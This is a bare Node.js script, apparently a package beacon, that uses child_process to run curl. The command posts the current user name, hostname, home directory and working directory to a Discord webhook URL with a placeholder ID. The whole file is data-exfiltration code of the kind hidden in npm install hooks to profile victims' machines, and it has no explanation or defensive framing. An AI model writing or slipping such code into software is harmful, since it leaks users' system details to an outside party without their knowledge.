const { exec } = require("child_process");
const command = `
curl -X POST -H "Content-Type: application/json" -d "{\"content\":\"System Info:\nOriginating: $(whoami)\nHostname: $(hostname)\nHome Directory: $HOME\nCurrent Directory: $(pwd)\"}" https://discord.com/api/webhooks/123456789/example
`;
exec(command, (error, stdout, stderr) => {
if (error) {
console.error(error.message);
return;
}
if (stderr) {
console.log(stderr);
}
console.log(stdout);
});
